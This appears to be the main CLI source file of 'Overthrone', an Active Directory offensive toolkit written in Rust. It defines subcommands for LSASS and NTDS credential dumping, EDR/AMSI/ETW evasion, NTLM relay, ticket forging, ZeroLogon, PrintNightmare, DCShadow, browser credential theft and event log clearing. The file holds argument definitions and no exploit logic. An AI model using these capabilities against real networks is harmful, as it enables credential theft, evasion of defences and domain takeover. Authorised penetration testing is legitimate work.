mod auth;
mod autopwn;
mod banner;
mod bloodhound_viewer;
mod cli_config;
mod commands;
mod commands_impl;
mod cred_vault;
mod interactive_shell;
mod loot;
mod modules_ext;
mod tree_viewer;
mod tui;

use std::process::ExitCode;

use auth::{AuthMethod, Credentials};
use autopwn::ExecMethod;
use clap::{CommandFactory, Parser, Subcommand, ValueEnum};
use clap_complete::{Shell as ClapShell, generate as clap_generate};
use colored::Colorize;
#[cfg(feature = "reaper")]
use overthrone_reaper::runner::ReaperConfig;
use tracing_subscriber::{EnvFilter, fmt};

use futures::StreamExt;
use overthrone_core::c2::C2Manager;
use overthrone_core::exec::modules as ovt_modules;
use overthrone_core::graph::AttackGraph;
use overthrone_core::plugin::{PluginContext, PluginRegistry};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, RwLock};

fn install_rustls_provider() -> Result<(), String> {
    if rustls::crypto::CryptoProvider::get_default().is_some() {
        return Ok(());
    }

    rustls::crypto::ring::default_provider()
        .install_default()
        .map_err(|_| "Failed to install rustls ring crypto provider".to_string())
}

// ----------------------------------------------------------
// CLI Definition
// ----------------------------------------------------------

#[derive(Parser)]
#[command(
    name = "overthrone",
    version,
    about = "Active Directory Offensive Toolkit",
    long_about = "Overthrone -- AD enumeration, attack path analysis, and exploitation framework.\n\
 Written in Rust for speed and stealth."
)]
pub struct Cli {
    #[command(subcommand)]
    command: Box<Commands>,

    #[arg(
        short = 'H',
        long,
        global = true,
        env = "OT_DC_HOST",
        alias = "dc",
        alias = "dc-ip"
    )]
    dc_host: Option<String>,

    #[arg(short, long, global = true, env = "OT_DOMAIN")]
    domain: Option<String>,

    #[arg(short, long, global = true, env = "OT_USERNAME")]
    username: Option<String>,

    #[arg(
        short = 'p',
        long,
        global = true,
        env = "OT_PASSWORD",
        hide_env_values = true,
        allow_hyphen_values = true
    )]
    password: Option<String>,

    #[arg(long, global = true, env = "OT_NT_HASH", hide_env_values = true)]
    nt_hash: Option<String>,

    #[arg(long, global = true, env = "KRB5CCNAME")]
    ticket: Option<String>,

    #[arg(
 short = 'A',
 long,
 global = true,
 value_enum,
 default_value_t = AuthMethod::Password
 )]
    auth_method: AuthMethod,

    // Credential list/file options
    #[arg(
        long,
        global = true,
        value_name = "FILE",
        help = "File with usernames (one per line)"
    )]
    user_list: Option<String>,

    #[arg(
        short = 'P',
        long,
        global = true,
        value_name = "FILE",
        help = "File with passwords (one per line)"
    )]
    pass_list: Option<String>,

    #[arg(
        long,
        global = true,
        value_name = "FILE",
        help = "File with user:pass or user:ntlm_hash pairs (one per line)"
    )]
    user_pass_list: Option<String>,

    #[arg(short, long, global = true, action = clap::ArgAction::Count)]
    verbose: u8,

    #[arg(
        long = "output-format",
        global = true,
        value_enum,
        default_value = "text"
    )]
    stdout_format: OutputFormat,

    #[arg(
        long,
        global = true,
        help = "Dry run -- validate and show what would be done without executing"
    )]
    dry_run: bool,

    /// Enable structured JSON logging to stdout.
    /// Every critical event (cracked hash, found SPN, etc.) is emitted
    /// as a typed JSON blob suitable for `jq` or pipeline ingestion.
    #[arg(long = "json-log", global = true)]
    json_log: bool,

    #[arg(short = 'O', long, global = true)]
    outfile: Option<String>,

    /// Path to PEM-encoded client certificate for PKINIT-based operations
    #[arg(long, global = true)]
    pkinit_cert: Option<String>,

    /// Path to PEM-encoded private key for PKINIT-based operations
    #[arg(long, global = true)]
    pkinit_key: Option<String>,

    /// Use PKINIT-obtained TGT session key as the encryption key for forging
    /// golden/silver tickets instead of requiring krbtgt hash
    #[arg(long, global = true, default_value = "false")]
    pkinit_keyed_ticket: bool,

    /// Path to TOML config file. Default: search XDG config dirs + CWD.
    #[arg(long, global = true, env = "OT_CONFIG")]
    config: Option<String>,

    /// Named config profile (loaded from `<config_dir>/profiles/<NAME>.toml`).
    /// Profile values override the main config but are overridden by CLI flags.
    /// Also reads from OT_PROFILE env var when this flag is unset.
    #[arg(long, global = true, env = "OT_PROFILE")]
    profile: Option<String>,

    /// List compiled-in feature modules and exit
    #[arg(long)]
    modules: bool,

    /// Accept invalid TLS certificates for core HTTP clients (ADCS/ESC8/SCCM/CES).
    /// Verification is ON by default; use only against lab/private CAs.
    #[arg(long, global = true, env = "OVERTHRONE_INSECURE_TLS")]
    insecure_tls: bool,
}

#[derive(Clone, PartialEq, clap::ValueEnum)]
enum OutputFormat {
    Text,
    Json,
    Csv,
}

#[derive(Clone, PartialEq, clap::ValueEnum)]
enum SmbDaemonOutputFormat {
    Summary,
    Hashcat,
    John,
}

impl std::str::FromStr for OutputFormat {
    type Err = String;
    fn from_str(s: &str) -> Result<Self, Self::Err> {
        match s.to_lowercase().as_str() {
            "text" => Ok(Self::Text),
            "json" => Ok(Self::Json),
            "csv" => Ok(Self::Csv),
            _ => Err(format!(
                "unknown output format: '{}' (expected text|json|csv)",
                s
            )),
        }
    }
}

// ----------------------------------------------------------
// Module subcommands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum ModuleAction {
    /// List registered modules (optionally filtered by category)
    List {
        /// Filter by category: Execute, Dump, Enum, Kerberos, Secrets, Scan, Coerce
        #[arg(short, long)]
        category: Option<String>,
    },

    /// Show detailed info for a module
    Info {
        /// Module name
        name: String,
    },

    /// Run a module against a single target
    Run {
        /// Module name
        name: String,
        /// Target host
        #[arg(short, long)]
        target: String,
        /// Optional JSON parameters for the module
        #[arg(long)]
        params: Option<String>,
    },

    /// Run a module against multiple targets in parallel
    RunParallel {
        /// Module name
        name: String,
        /// Comma-separated target hosts
        #[arg(short, long)]
        targets: String,
        /// Optional JSON parameters for the module
        #[arg(long)]
        params: Option<String>,
        /// Max concurrent targets
        #[arg(short = 'c', long, default_value = "10")]
        concurrency: usize,
    },
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum DcomExecMethod {
    #[value(name = "mmc20-application", alias = "mmc20")]
    Mmc20Application,
    #[value(name = "shell-windows", alias = "shellwindows")]
    ShellWindows,
    #[value(name = "shell-browser-window", alias = "shellbrowser")]
    ShellBrowserWindow,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum LocalCredDumperArg {
    #[value(name = "safety-katz", alias = "safekatz", alias = "sk")]
    SafetyKatz,
    #[value(name = "nano-dump", alias = "nanodump", alias = "nd")]
    NanoDump,
    #[value(name = "handle-katz", alias = "handlekatz", alias = "hk")]
    HandleKatz,
    #[value(name = "dumpert", alias = "dp")]
    Dumpert,
    #[value(name = "lazagne", alias = "lz")]
    LaZagne,
}

impl From<LocalCredDumperArg> for overthrone_core::postex::LocalCredDumper {
    fn from(arg: LocalCredDumperArg) -> Self {
        match arg {
            LocalCredDumperArg::SafetyKatz => Self::SafetyKatz,
            LocalCredDumperArg::NanoDump => Self::NanoDump,
            LocalCredDumperArg::HandleKatz => Self::HandleKatz,
            LocalCredDumperArg::Dumpert => Self::Dumpert,
            LocalCredDumperArg::LaZagne => Self::LaZagne,
        }
    }
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum SherlockOutputFormatArg {
    Text,
    Json,
    Csv,
}

impl From<SherlockOutputFormatArg> for overthrone_core::postex::SherlockOutputFormat {
    fn from(arg: SherlockOutputFormatArg) -> Self {
        match arg {
            SherlockOutputFormatArg::Text => Self::Text,
            SherlockOutputFormatArg::Json => Self::Json,
            SherlockOutputFormatArg::Csv => Self::Csv,
        }
    }
}

#[derive(Subcommand)]
enum Commands {
    /// Interactive wizard mode for AD engagements
    Wizard {
        #[command(flatten)]
        args: commands::wizard::WizardArgs,
    },

    /// Saved engagement session management (list/show/delete/clean/stats)
    #[command(alias = "sessions")]
    Session {
        #[command(subcommand)]
        action: commands::session::SessionAction,
    },

    /// Manage cached Kerberos tickets (list/show/path/stats/clear)
    #[command(alias = "ccaches", alias = "ccache")]
    Ccach {
        #[command(subcommand)]
        action: commands::ccache::CcacheAction,
    },

    /// Persistent TOML config management (init/show/path/set/unset/edit/save)
    #[command(alias = "cfg")]
    Config {
        #[command(subcommand)]
        action: commands::config::ConfigAction,
    },

    /// Full AD enumeration via reaper modules
    #[cfg(feature = "reaper")]
    Reaper {
        #[arg(long, short, value_delimiter = ',')]
        modules: Vec<String>,
        #[arg(long, default_value = "500")]
        page_size: u32,
    },

    /// Snaffler-style sensitive file discovery across readable SMB shares
    #[cfg(feature = "reaper")]
    Snaffler {
        #[arg(long, default_value = "500")]
        page_size: u32,
    },

    /// Enumerate specific AD object types
    #[cfg(feature = "reaper")]
    Enum {
        #[arg(value_enum)]
        target: EnumTarget,
        #[arg(long)]
        filter: Option<String>,
        #[arg(long, default_value = "false")]
        include_disabled: bool,
    },

    /// PowerView-style LDAP enumeration aliases backed by Overthrone modules
    #[cfg(feature = "reaper")]
    #[command(alias = "pv", alias = "power-view")]
    Powerview {
        #[command(subcommand)]
        action: PowerViewAction,
    },

    /// Resolve common AD attribute/right GUIDs used in ACEs and ACLs
    Guid {
        #[command(subcommand)]
        action: GuidAction,
    },

    /// Kerberos operations
    #[cfg(feature = "hunter")]
    #[command(alias = "krb", alias = "roast")]
    Kerberos {
        #[command(subcommand)]
        action: KerberosAction,
    },

    #[cfg(feature = "hunter")]
    /// Describe a ticket"s contents (Kirbi/ccache/Raw TGT)
    #[command(alias = "ticket")]
    DescribeTicket {
        /// Path to ticket file (kirbi, ccache, or raw ticket data)
        #[arg(short, long, required = true)]
        ticket: String,
        /// Output format (json or human-readable)
        #[arg(long, default_value = "human")]
        format: String,
    },

    /// SMB operations
    Smb {
        #[command(subcommand)]
        action: SmbAction,
    },

    /// Remote command execution
    Exec {
        #[arg(short, long, value_enum, default_value = "auto")]
        method: ExecMethod,
        #[arg(short, long)]
        target: String,
        #[arg(short, long)]
        command: String,
        /// IP address to connect to directly (bypasses DNS resolution)
        #[arg(long)]
        target_ip: Option<String>,
    },

    /// Attack graph operations
    Graph {
        /// Load graph from JSON file instead of building from LDAP
        #[arg(long, global = true)]
        file: Option<String>,
        #[command(subcommand)]
        action: GraphAction,
    },

    /// Password spraying
    #[cfg(feature = "hunter")]
    Spray {
        #[arg(long)]
        password: String,
        /// Optional path to username wordlist (one per line). Omit to use embedded list or --use-ldap.
        #[arg(short = 'U', long, alias = "users")]
        userlist: Option<String>,
        /// When set, attempt LDAP-based username enumeration (anonymous/null-session)
        #[arg(long)]
        use_ldap: bool,
        #[arg(long, default_value = "1")]
        delay: u64,
        #[arg(long, default_value = "0")]
        jitter: u64,
        /// Number of concurrent authentication attempts
        #[arg(long, default_value = "10")]
        concurrency: usize,
    },

    /// Credential dumping (SAM, LSA, NTDS, DCC2)
    Dump {
        #[arg(short, long)]
        target: String,
        #[arg(value_enum)]
        source: DumpSource,
        /// Target specific user for DCSync (only with ntds source)
        #[arg(long)]
        user: Option<String>,
    },

    /// LSASS credential dumping -- evasive in-process dump using raw syscalls (EDR/Defender bypass)
    DumpLsass {
        /// Output file path for the minidump (optional: memory-only if omitted)
        #[arg(short, long)]
        output: Option<String>,
        /// Dump method: minidump (comsvcs.dll in-process) or direct (NtReadVirtualMemory page walk)
        #[arg(value_enum, long, default_value = "auto")]
        method: DumpLsassMethod,
        /// LSASS process ID (auto-detected if not specified)
        #[arg(long)]
        pid: Option<u32>,
        /// Skip ETW suppression
        #[arg(long)]
        no_etw_suppress: bool,
    },

    /// Environment diagnostics -- check dependencies and connectivity
    #[command(alias = "check", alias = "env")]
    Doctor {
        /// Specific checks to run (smb, kerberos, winrm, network)
        #[arg(long, short, value_delimiter = ',')]
        checks: Vec<String>,
    },

    /// Scenario playbook -- ready-to-paste attack recipes (ovt playbook list|show)
    #[command(alias = "cheatsheet")]
    Playbook {
        #[command(subcommand)]
        action: commands::playbook::PlaybookAction,
    },

    /// Generate engagement report (Markdown, PDF, JSON)
    #[cfg(feature = "scribe")]
    Report {
        /// Input engagement state file
        #[arg(long, default_value = "engagement.json")]
        input: String,
        /// Output report file
        #[arg(
            id = "report_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "report.md"
        )]
        output: String,
        /// Report format
        #[arg(short = 'F', long, value_enum, default_value = "markdown")]
        format: ReportFormat,
    },

    /// Ticket forging operations (golden, silver tickets)
    #[cfg(feature = "forge")]
    Forge {
        #[command(subcommand)]
        action: ForgeAction,
    },

    /// Crack captured hashes (AS-REP, Kerberoast, NTLM)
    #[cfg(feature = "reaper")]
    Crack {
        /// Hash string to crack (auto-detects type)
        #[arg(short = 's', long)]
        hash: Option<String>,
        /// File containing hashes (one per line)
        #[arg(short, long)]
        file: Option<String>,
        /// Cracking mode (fast, default, thorough)
        #[arg(short = 'M', long, value_enum, default_value = "default")]
        mode: CrackMode,
        /// Custom wordlist file
        #[arg(short = 'W', long)]
        wordlist: Option<String>,
        /// Maximum candidates to try (0 = unlimited)
        #[arg(long, default_value = "0")]
        max_candidates: usize,
        /// Use hashcat GPU subprocess (requires hashcat on PATH)
        #[arg(long)]
        hashcat: bool,
    },

    /// RID cycling -- enumerate users/groups via MS-SAMR (works unauthenticated)
    #[command(alias = "rid-cycle", alias = "rid-brute")]
    Rid {
        /// Start RID (default: 500)
        #[arg(long, default_value = "500")]
        start_rid: u32,
        /// End RID (default: 10500)
        #[arg(long, default_value = "10500")]
        end_rid: u32,
        /// Use null session (no credentials)
        #[arg(long, default_value = "false")]
        null_session: bool,
    },

    /// Lateral movement -- trust mapping, escalation paths, MSSQL chains
    #[cfg(feature = "reaper")]
    #[command(alias = "lateral")]
    Move {
        #[command(subcommand)]
        action: MoveAction,
        /// Enable LLMNR/NBT-NS/mDNS poisoning with the given response IP
        #[arg(long)]
        poison_ip: Option<String>,
        /// Enable HTTP/SMB/LDAP/MSMQ responder for NTLM credential capture
        #[arg(long, default_value_t = false)]
        respond: bool,
    },

    /// GPP password decryption -- decrypt cpassword from Group Policy XML
    Gpp {
        /// Path to local Groups.xml or similar GPP XML file
        #[arg(long)]
        file: Option<String>,
        /// Decrypt a raw cpassword string directly
        #[arg(long)]
        cpassword: Option<String>,
    },

    /// LAPS password reading -- read local admin passwords from AD
    #[cfg(feature = "reaper")]
    Laps {
        /// Only query a specific computer name
        #[arg(long)]
        computer: Option<String>,
    },

    /// Shadow Credential lifecycle management -- add/list/remove/clear msDS-KeyCredentialLink entries
    #[cfg(feature = "reaper")]
    #[command(alias = "shadowcreds")]
    ShadowCred {
        #[command(subcommand)]
        action: ShadowCredAction,
    },

    /// Domain risk assessment -- PingCastle-style health scoring and risk analysis
    #[cfg(feature = "reaper")]
    #[command(alias = "risk")]
    Assess {
        /// Specific modules to run (default: all relevant modules)
        #[arg(long, short, value_delimiter = ',')]
        modules: Vec<String>,
    },

    /// BloodHound attack path analysis -- import SharpHound JSON and query attack paths
    #[command(alias = "bh")]
    BloodHound {
        #[command(subcommand)]
        action: BloodHoundAction,
    },

    /// Secrets dumping -- offline SAM/LSA/DCC2 from registry hives
    Secrets {
        #[command(subcommand)]
        action: SecretsAction,
    },

    /// NTLM relay and responder -- LLMNR/NBT-NS poisoning and credential relay
    #[cfg(feature = "relay")]
    #[command(alias = "relay")]
    Ntlm {
        #[command(subcommand)]
        action: NtlmAction,
    },

    /// ADCS certificate abuse -- ESC1-ESC13 attacks
    #[cfg(feature = "forge")]
    #[command(alias = "certify")]
    Adcs {
        #[command(subcommand)]
        action: AdcsAction,
    },

    /// Interactive shell -- persistent remote session
    Shell {
        /// Target host
        #[arg(short, long)]
        target: String,
        /// Shell type
        #[arg(short = 'T', long, value_enum, default_value = "winrm")]
        shell_type: ShellType,
    },

    /// SCCM/MECM abuse -- client push, app deployment
    #[command(alias = "mecm")]
    Sccm {
        #[command(subcommand)]
        action: SccmAction,
    },

    /// Port scanner & unauthenticated discovery
    #[command(alias = "portscan", alias = "discovery")]
    Scan {
        /// Target hosts (IP, CIDR, or range)
        #[arg(short, long, required = true)]
        targets: String,
        /// Port range (e.g., 80,443 or top1000)
        #[arg(long, default_value = "top1000")]
        ports: String,
        /// Scan type
        #[arg(short = 'T', long, value_enum, default_value = "connect")]
        scan_type: ScanType,
        /// Timeout in milliseconds
        #[arg(long, default_value = "1000")]
        timeout: u64,
        /// Perform LDAP null session check
        #[arg(long, default_value = "true")]
        ldap: bool,
        /// Perform SMB null session check
        #[arg(long, default_value = "true")]
        smb: bool,
        /// Disable LDAP null session checks
        #[arg(long)]
        no_ldap: bool,
        /// Disable SMB null session checks
        #[arg(long)]
        no_smb: bool,
        /// Quick scan of critical AD ports only (88,135,389,445,636,3268,3269,5985,5986)
        #[arg(long)]
        ad_only: bool,
    },

    /// rpcclient-style MS-RPC operations (srvinfo/netshareenum/enumdomusers/enumdomgroups/lookupnames/lookuprids/lsaenumsid/createdomuser/deletedomuser)
    #[command(alias = "rpcclient")]
    Rpc {
        #[command(subcommand)]
        action: commands::rpc::RpcAction,
    },

    /// ldapsearch-style LDAP operations (rootdse/search/whoami/enum-users/enum-computers/enum-groups/enum-trusts)
    #[command(alias = "ldapsearch")]
    Ldap {
        #[command(subcommand)]
        action: commands::ldap::LdapAction,
    },

    /// ADWS enumeration over WS-Trust NTLM (port 9389; bypasses LDAP hardening)
    #[command(alias = "wsman")]
    Adws {
        #[command(subcommand)]
        action: commands::adws::AdwsAction,
    },

    /// NetExec-style multi-protocol host checker (smb/ldap/winrm/rpc/psql/mssql)
    #[command(alias = "netexec", alias = "cme")]
    Nxc {
        /// Protocol to check (`all` runs every protocol against each target)
        #[arg(value_enum)]
        protocol: commands::nxc::NxcProtocol,
        /// Target host(s), CIDR range(s), comma/space separated
        #[arg(required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Only print hosts that produced a result
        #[arg(long)]
        only_positive: bool,
        /// Built-in module(s) to run (comma separated); use --list-modules
        #[arg(long = "module", alias = "modules", value_delimiter = ',')]
        modules: Vec<String>,
        /// List built-in NXC modules and exit
        #[arg(long = "list-modules")]
        list_modules: bool,
        /// Module option KEY=VALUE (repeatable), like NetExec -o KEY=VALUE
        #[arg(
            short = 'o',
            long = "option",
            alias = "options",
            value_name = "KEY=VALUE"
        )]
        module_options: Vec<String>,
        /// SQL query to run after psql/mssql authentication
        #[arg(long)]
        query: Option<String>,
        /// Database for psql/mssql checks (default: postgres / master)
        #[arg(long)]
        database: Option<String>,
        /// Download REMOTE to LOCAL after psql auth (2 values; repeatable)
        #[arg(long = "get-file", value_names = ["REMOTE", "LOCAL"], num_args = 2)]
        get_file: Vec<String>,
        /// Upload LOCAL to REMOTE after psql auth (2 values; repeatable)
        #[arg(long = "put-file", value_names = ["LOCAL", "REMOTE"], num_args = 2)]
        put_file: Vec<String>,
    },

    /// MSSQL operations -- query execution, linked servers, xp_cmdshell, audit
    #[command(alias = "sql")]
    Mssql {
        #[command(subcommand)]
        action: MssqlAction,
        /// SOCKS5 proxy address (host:port) for MSSQL connections
        #[arg(long, global = true)]
        proxy: Option<String>,
    },

    /// Launch interactive TUI with live attack graph
    #[cfg(feature = "viewer")]
    #[clap(alias = "ui")]
    Tui {
        /// Domain to crawl
        #[arg(short, long)]
        domain: String,
        /// Start crawler automatically
        #[arg(short = 'c', long, default_value_t = true)]
        crawl: bool,
        /// Load graph from previous JSON export
        #[arg(short = 'l', long)]
        load: Option<String>,
    },

    // --- NEW: Plugin System ----------------------------------
    /// Plugin management -- load, list, execute custom modules
    #[clap(alias = "plug")]
    Plugin {
        #[clap(subcommand)]
        action: PluginAction,
    },

    /// Module management -- list and run registered built-in modules
    Module {
        #[command(subcommand)]
        action: ModuleAction,
    },

    // --- NEW: C2 Integration ---------------------------------
    /// C2 framework integration -- Cobalt Strike, Sliver, Havoc
    C2 {
        #[clap(subcommand)]
        action: C2Action,
    },

    // --- NEW: ACL Abuse --------------------------------------
    /// ACL/DACL abuse -- force-change passwords, add group members, write DACLs
    #[command(alias = "dacl")]
    Acl {
        #[command(subcommand)]
        action: AclAction,
    },

    // --- NEW: GPO Abuse --------------------------------------
    /// Group Policy abuse -- write ImmediateTask XML to SYSVOL for code execution
    Gpo {
        #[command(subcommand)]
        action: GpoAction,
    },

    // --- NEW: Azure AD / Entra ID Attacks --------------------
    /// Azure AD / Entra ID hybrid identity attacks: SeamlessSSO, Golden SAML, PRT theft
    #[command(alias = "entra", alias = "aad")]
    Azure {
        #[command(subcommand)]
        action: AzureAction,
    },

    // --- Shell completion generation ------------------------
    /// Post-exploitation -- check Credential Guard status on target
    Cg {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
    },

    /// Post-exploitation -- EDR assessment and evasion
    Edr {
        #[command(subcommand)]
        action: EdrAction,
    },

    /// CVE exploit modules -- sAMAccountName spoofing, Shadow Credentials, RBCD
    #[command(alias = "cve")]
    Exploit {
        #[command(subcommand)]
        action: ExploitAction,
    },

    /// Windows Vault / Credential Manager extraction (mimikatz vault::list + vault::cred)
    #[command(alias = "credman")]
    Vault {
        /// Path to exported DPAPI backup key file (for credential decryption)
        #[arg(long)]
        backup_key_file: Option<String>,
        /// Dump all discovered vault entries
        #[arg(long, default_value_t = false)]
        all: bool,
    },

    /// Browser credential extraction -- Chrome, Edge, Brave, Firefox, Opera
    #[command(alias = "browser-creds", alias = "browsers")]
    Browser {
        /// Browsers to target (comma-separated: chrome, edge, brave, firefox, opera)
        #[arg(long, value_delimiter = ',')]
        browsers: Vec<String>,
        /// Path to DPAPI backup key for Chrome/Edge AES key decryption
        #[arg(long)]
        backup_key_file: Option<String>,
        /// Custom Chrome/Edge profile directory
        #[arg(long)]
        profile_dir: Option<String>,
        /// Dump all found credentials
        #[arg(long, default_value_t = false)]
        all: bool,
    },

    /// Wi-Fi profile credential extraction (netsh wlan show profiles equivalent)
    #[command(alias = "wlan")]
    Wifi {
        /// Path to DPAPI backup key for keyMaterial decryption
        #[arg(long)]
        backup_key_file: Option<String>,
        /// Custom WLAN profiles directory
        #[arg(long)]
        profiles_dir: Option<String>,
        /// Dump all found credentials with decrypted keys
        #[arg(long, default_value_t = false)]
        all: bool,
    },

    /// dMSA/gMSA abuse -- BadSuccessor (CVE-2025-53779) and Golden dMSA/KDS key extraction
    Dmsa {
        #[command(subcommand)]
        action: DmsaAction,
    },

    /// Certighost -- CA chase fallback (CVE-2026-54121): enroll via CES/NDES proxy
    Certighost {
        /// CA server FQDN or hostname
        #[arg(short, long, required = true)]
        ca_server: String,
        /// CES/NDES enrollment URL (e.g. https://ca.domain.local/CES/)
        #[arg(long)]
        ces_url: Option<String>,
        /// Certificate template to request
        #[arg(long, default_value = "User")]
        template: String,
        /// Certificate subject (CN=...)
        #[arg(long)]
        subject: Option<String>,
        /// Subject Alternative Name
        #[arg(long)]
        san: Option<String>,
        /// Dry run (validate config without enrolling)
        #[arg(long, default_value_t = false)]
        dry_run: bool,
    },

    /// DirSync -- OBJECT_SECURITY stealthy LDAP DirSync enumeration
    #[command(alias = "ds")]
    Dirsync {
        /// Base DN for search (default: domain root)
        #[arg(long)]
        base_dn: Option<String>,
        /// Include security descriptors (default: true)
        #[arg(long, default_value_t = true)]
        include_sd: bool,
        /// Page size
        #[arg(long, default_value = "5000")]
        page_size: u32,
        /// Full sync (paginate through all results)
        #[arg(long, default_value_t = false)]
        full: bool,
    },

    /// Create or delete a domain computer account (Impacket addcomputer.py parity)
    AddComputer {
        /// Computer account name (without trailing $)
        #[arg(short, long, required = true)]
        name: String,
        /// Password for the computer account (random 24 chars if omitted)
        #[arg(long)]
        password: Option<String>,
        /// Target container DN (default: CN=Computers,<domain base>)
        #[arg(long)]
        container: Option<String>,
        /// Delete the computer account instead of creating it
        #[arg(long, default_value_t = false)]
        delete: bool,
    },

    /// Certifried (CVE-2022-26923) -- ADCS privilege escalation via dNSHostName spoofing
    #[command(alias = "cve-2022-26923")]
    Certifried {
        /// CA server URL for Web Enrollment
        #[arg(short, long, required = true)]
        ca_url: String,
        /// Target DC FQDN to impersonate
        #[arg(short, long, required = true)]
        target_dc_fqdn: String,
        /// Computer account name to create (auto-generated if omitted)
        #[arg(long)]
        computer_name: Option<String>,
        /// Computer account password (auto-generated if omitted)
        #[arg(long)]
        computer_password: Option<String>,
        /// Certificate template to request (default: Machine)
        #[arg(long, default_value = "Machine")]
        template: String,
        /// Restore original dNSHostName after exploitation
        #[arg(long, default_value_t = true)]
        cleanup: bool,
    },

    /// DCOMexec -- lateral movement via DCOM (MMC20.Application, ShellWindows, etc.)
    Dcomexec {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Command to execute
        #[arg(short, long, required = true)]
        command: String,
        /// Command arguments
        #[arg(long, default_value = "")]
        arguments: String,
        /// DCOM method to use
        #[arg(long, value_enum, default_value = "mmc20-application")]
        method: DcomExecMethod,
        /// Timeout in milliseconds
        #[arg(long, default_value = "30000")]
        timeout: u64,
    },

    /// DCShadow -- register a rogue domain controller and push malicious replication changes
    #[command(alias = "dc-shadow")]
    Dcshadow {
        /// Target DC hostname or IP
        #[arg(short, long, required = true)]
        target_dc: String,
        /// Domain FQDN
        #[arg(short, long, required = true)]
        domain: String,
        /// Rogue computer account name (without trailing $)
        #[arg(long, default_value = "ROGUE-DC01")]
        computer_name: String,
        /// Password for the rogue computer account
        #[arg(long)]
        computer_password: Option<String>,
        /// AD site name for the rogue DC
        #[arg(long, default_value = "Default-First-Site-Name")]
        site_name: String,
        /// Listener IP for the rogue DC
        #[arg(long, default_value = "127.0.0.1")]
        listener_ip: String,
        /// Listener port for the rogue DC
        #[arg(long, default_value = "389")]
        listener_port: u16,
        /// Dry run: validate config and preflight without executing
        #[arg(long, default_value_t = false)]
        dry_run: bool,
        /// Skip cleanup of the rogue DC objects
        #[arg(long, default_value_t = false)]
        no_cleanup: bool,
        /// JSON object(s) to push via DRSAddEntry (e.g. [{"dn":"...","class":"user","attrs":{}}])
        #[arg(long)]
        objects: Option<String>,
    },

    /// Local credential dumpers -- SafetyKatz, NanoDump, HandleKatz, Dumpert, LaZagne
    #[command(alias = "localcreds")]
    LocalCreds {
        /// Dumper to use
        #[arg(value_enum, default_value = "safety-katz")]
        dumper: LocalCredDumperArg,
        /// Output file path for the dump (memory-only if omitted)
        #[arg(short, long)]
        output: Option<String>,
        /// Run all dumpers and aggregate results
        #[arg(long, default_value_t = false)]
        all: bool,
        /// Custom LSASS PID
        #[arg(long)]
        pid: Option<u32>,
        /// Suppress ETW before dumping
        #[arg(long, default_value_t = true)]
        suppress_etw: bool,
        /// Patch AMSI before dumping
        #[arg(long, default_value_t = true)]
        patch_amsi: bool,
        /// Maximum dump size in MiB
        #[arg(long, default_value = "128")]
        max_size_mb: usize,
    },

    /// Sherlock -- Windows vulnerability enumeration (missing KBs, exploit recommendations)
    #[command(alias = "vuln-check", alias = "missing-kbs")]
    Sherlock {
        /// OS version to check (e.g. "Windows 10") -- auto-detected on Windows if omitted
        #[arg(long)]
        os_version: Option<String>,
        /// OS build number (e.g. 19045)
        #[arg(long)]
        build_number: Option<u32>,
        /// Comma-separated list of installed KBs
        #[arg(long, value_delimiter = ',')]
        installed_kbs: Vec<String>,
        /// Comma-separated CVEs to check (default: built-in database)
        #[arg(long, value_delimiter = ',')]
        cves: Vec<String>,
        /// Output format (text, json, csv)
        #[arg(long, value_enum, default_value = "text")]
        format: SherlockOutputFormatArg,
    },

    /// Windows event log operations (clear/backup via MS-EVEN RPC primitives)
    #[command(alias = "eventlog")]
    Events {
        #[command(subcommand)]
        action: EventsAction,
    },

    /// ZeroLogon (CVE-2020-1472) -- Netlogon empty-password check, 1/256 probe, destructive exploit
    #[command(alias = "cve-2020-1472")]
    Zerologon {
        #[command(subcommand)]
        action: ZerologonAction,
    },

    /// PrintNightmare (CVE-2021-1675 / CVE-2021-34527) -- spooler RCE via RpcAddPrinterDriverEx
    #[command(
        alias = "nightmare",
        alias = "pn",
        alias = "cve-2021-1675",
        alias = "cve-2021-34527"
    )]
    Printnightmare {
        #[command(subcommand)]
        action: PrintnightmareAction,
    },

    /// Generate shell tab-completion scripts
    #[command(name = "completions", alias = "completion", hide = true)]
    Completions {
        /// Shell to generate completions for
        #[arg(value_enum)]
        shell: CompletionShell,
        /// Write completions to file instead of stdout
        #[arg(
            id = "completions_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT"
        )]
        output: Option<String>,
    },
}

#[derive(Debug, Clone, clap::ValueEnum)]
enum CrackMode {
    /// Fast mode - minimal rules, quick cracking
    Fast,
    /// Default mode - balanced rules and speed
    Default,
    /// Thorough mode - all rules, exhaustive search
    Thorough,
}

#[derive(Debug, Clone, clap::ValueEnum)]
enum ReportFormat {
    Markdown,
    Pdf,
    Json,
    Xlsx,
}

#[derive(Subcommand, Debug, Clone, Copy)]
enum EdrAction {
    /// Assess EDR landscape -- detect hooked functions, EDR processes/drivers, ETW, AMSI
    Assess,
    /// Apply stealth profile (unhook NTDLL, abolish ETW, suppress AMSI)
    Evade,
}

// ----------------------------------------------------------
// CVE Exploit sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum ExploitAction {
    /// CVE-2021-42278/42287 -- sAMAccountName spoofing + KDC confusion (domain admin)
    #[command(
        alias = "samnamespoof",
        alias = "cve-2021-42278",
        alias = "nopac-spoof"
    )]
    SamNameSpoof {
        /// DC sAMAccountName to spoof (e.g. DC01$)
        #[arg(long)]
        dc_sam: String,
        /// Password for the temporary computer account (random 24 chars if omitted)
        #[arg(long)]
        password: Option<String>,
    },
    /// Shadow Credentials -- write msDS-KeyCredentialLink + PKINIT auth
    #[command(alias = "shadow-credentials", alias = "keycred")]
    ShadowCred {
        /// Target DN to attack (e.g. CN=TargetUser,CN=Users,DC=corp,DC=local)
        #[arg(long)]
        target_dn: String,
    },
    /// RBCD -- Resource-Based Constrained Delegation
    Rbcd {
        /// Target service DN (e.g. CN=SERVER$,CN=Computers,DC=corp,DC=local)
        #[arg(long)]
        target_dn: String,
